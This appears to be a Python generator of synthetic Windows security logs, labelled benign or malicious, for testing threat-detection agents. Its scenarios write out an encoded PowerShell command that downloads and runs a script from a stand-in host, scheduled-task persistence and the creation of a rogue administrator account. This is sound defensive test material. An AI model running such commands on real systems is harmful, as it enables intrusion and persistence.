"""Controlled synthetic scenarios. Events are inert text records only (nothing is executed).

Ground-truth labels are written to a SEPARATE manifest and never into the event files,
so agent inputs cannot leak labels.
"""
from __future__ import annotations

import base64
import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

T0 = datetime(2025, 3, 10, 9, 0, 0, tzinfo=timezone.utc)


def _ts(minutes: float) -> str:
    return (T0 + timedelta(minutes=minutes)).strftime("%Y-%m-%dT%H:%M:%S.000Z")


def _sysmon_proc(m, host, user, img, pid, parent, ppid, cmd):
    return {"EventID": 1, "Channel": "Microsoft-Windows-Sysmon/Operational", "Provider": "Microsoft-Windows-Sysmon",
            "UtcTime": _ts(m), "Computer": host, "User": user, "Image": img, "ProcessId": pid,
            "ParentImage": parent, "ParentProcessId": ppid, "CommandLine": cmd}


def _logon(m, host, user, ip, ok=True):
    return {"EventID": 4624 if ok else 4625, "Channel": "Security", "Provider": "Microsoft-Windows-Security-Auditing",
            "TimeCreated": _ts(m), "Computer": host, "TargetUserName": user, "IpAddress": ip,
            "LogonType": 3 if ip else 2}


def _net(m, host, user, img, pid, dip, dport):
    return {"EventID": 3, "Channel": "Microsoft-Windows-Sysmon/Operational", "Provider": "Microsoft-Windows-Sysmon",
            "UtcTime": _ts(m), "Computer": host, "User": user, "Image": img, "ProcessId": pid,
            "SourceIp": "10.0.0.15", "DestinationIp": dip, "DestinationPort": dport}


def _b64ps(s: str) -> str:
    return base64.b64encode(s.encode("utf-16-le")).decode()


def scenarios() -> dict[str, dict]:
    ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    cmd = r"C:\Windows\System32\cmd.exe"
    expl = r"C:\Windows\explorer.exe"
    enc = _b64ps("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/a.ps1')")
    S: dict[str, dict] = {}

    S["benign_auth"] = {"label": "benign", "technique": [], "events": [
        _logon(0, "WS01", "alice", "10.0.0.21"), _logon(5, "WS01", "bob", "10.0.0.22"),
        _logon(60, "WS01", "alice", "10.0.0.21"), _logon(3, "WS01", "carol", "10.0.0.23", ok=False),
        _logon(4, "WS01", "carol", "10.0.0.23")]}

    S["bruteforce_then_success"] = {"label": "malicious", "technique": ["T1110"], "events":
        [_logon(i * 0.2, "SRV01", "administrator", "198.51.100.77", ok=False) for i in range(25)]
        + [_logon(6, "SRV01", "administrator", "198.51.100.77", ok=True)]}

    S["encoded_powershell_download"] = {"label": "malicious", "technique": ["T1059.001", "T1105"], "events": [
        _sysmon_proc(0, "WS02", "CORP\\dave", word, 4120, expl, 3010, f'"{word}" /n invoice.docm'),
        _sysmon_proc(1, "WS02", "CORP\\dave", cmd, 5200, word, 4120, "cmd.exe /c powershell -nop -w hidden -enc " + enc),
        _sysmon_proc(1.1, "WS02", "CORP\\dave", ps, 5244, cmd, 5200,
                     f"powershell.exe -nop -w hidden -enc {enc}"),
        _net(1.5, "WS02", "CORP\\dave", ps, 5244, "203.0.113.50", 80)]}

    S["persistence_scheduled_task"] = {"label": "malicious", "technique": ["T1053.005"], "events": [
        _sysmon_proc(0, "WS03", "CORP\\erin", cmd, 6001, expl, 3011, "cmd.exe"),
        _sysmon_proc(0.5, "WS03", "CORP\\erin", r"C:\Windows\System32\schtasks.exe", 6010, cmd, 6001,
                     r'schtasks /create /tn "Updater" /tr "C:\Users\Public\upd.exe" /sc onlogon /ru SYSTEM'),
        {"EventID": 4698, "Channel": "Security", "TimeCreated": _ts(0.6), "Computer": "WS03",
         "SubjectUserName": "erin", "TaskName": "\\Updater"}]}

    S["privesc_new_admin"] = {"label": "malicious", "technique": ["T1136.001", "T1098"], "events": [
        _logon(0, "SRV02", "svc_backup", "10.0.0.50"),
        {"EventID": 4720, "Channel": "Security", "TimeCreated": _ts(2), "Computer": "SRV02",
         "SubjectUserName": "svc_backup", "TargetUserName": "support$adm"},
        {"EventID": 4732, "Channel": "Security", "TimeCreated": _ts(2.2), "Computer": "SRV02",
         "SubjectUserName": "svc_backup", "TargetUserName": "support$adm", "GroupName": "Administrators"}]}

    S["multi_stage_attack"] = {"label": "malicious", "technique": ["T1110", "T1059.001", "T1053.005", "T1021.002"],
        "events": ([_logon(i * 0.3, "SRV03", "admin", "198.51.100.9", ok=False) for i in range(12)]
                   + [_logon(5, "SRV03", "admin", "198.51.100.9", ok=True),
                      _sysmon_proc(6, "SRV03", "admin", ps, 7001, cmd, 6900,
                                   f"powershell -enc {enc}"),
                      _net(6.5, "SRV03", "admin", ps, 7001, "203.0.113.50", 443),
                      _sysmon_proc(8, "SRV03", "admin", r"C:\Windows\System32\schtasks.exe", 7010, ps, 7001,
                                   r'schtasks /create /tn "Sync" /tr "C:\ProgramData\s.exe" /sc daily'),
                      _net(10, "SRV03", "admin", r"C:\Windows\System32\net.exe", 7020, "10.0.0.60", 445)])}

    S["benign_admin_powershell"] = {"label": "benign", "technique": [], "events": [
        _logon(0, "ADM01", "CORP\\itadmin", "10.0.0.5"),
        _sysmon_proc(1, "ADM01", "CORP\\itadmin", ps, 8100, expl, 3012,
                     "powershell.exe -ExecutionPolicy RemoteSigned -File C:\\IT\\Scripts\\inventory.ps1"),
        _sysmon_proc(2, "ADM01", "CORP\\itadmin", r"C:\Windows\System32\schtasks.exe", 8110, ps, 8100,
                     r'schtasks /query /fo LIST'),
        _net(2.5, "ADM01", "CORP\\itadmin", ps, 8100, "10.0.0.200", 5985)]}

    S["benign_encoded_ps_approved"] = {"label": "benign", "technique": [], "events": [
        _sysmon_proc(0, "ADM02", "CORP\\itadmin", ps, 8200, r"C:\Program Files\Microsoft Configuration Manager\CcmExec.exe", 2200,
                     "powershell.exe -NoProfile -EncodedCommand " + _b64ps("Get-Service | Where Status -eq Running")),
        _net(0.5, "ADM02", "CORP\\itadmin", r"C:\Windows\CCM\CcmExec.exe", 2200, "10.0.0.201", 443)]}
    return S


def write_synthetic(out_dir: str | Path, manifest_dir: str | Path) -> dict:
    out, man = Path(out_dir), Path(manifest_dir)
    out.mkdir(parents=True, exist_ok=True)
    man.mkdir(parents=True, exist_ok=True)
    truth = {}
    for name, sc in scenarios().items():
        with (out / f"{name}.jsonl").open("w", encoding="utf-8") as f:
            for ev in sc["events"]:
                f.write(json.dumps(ev) + "\n")
        truth[name] = {"label": sc["label"], "attack_techniques": sc["technique"], "n_events": len(sc["events"])}
    (man / "synthetic_ground_truth.json").write_text(json.dumps(truth, indent=2), encoding="utf-8")
    (man / "synthetic_source.json").write_text(json.dumps(
        {"source": "AEGIS synthetic generator (aegis/security/synthetic.py)", "license": "project-internal",
         "note": "Inert records; no payloads executed. IPs from RFC 5737 documentation ranges."}, indent=2), encoding="utf-8")
    return truth
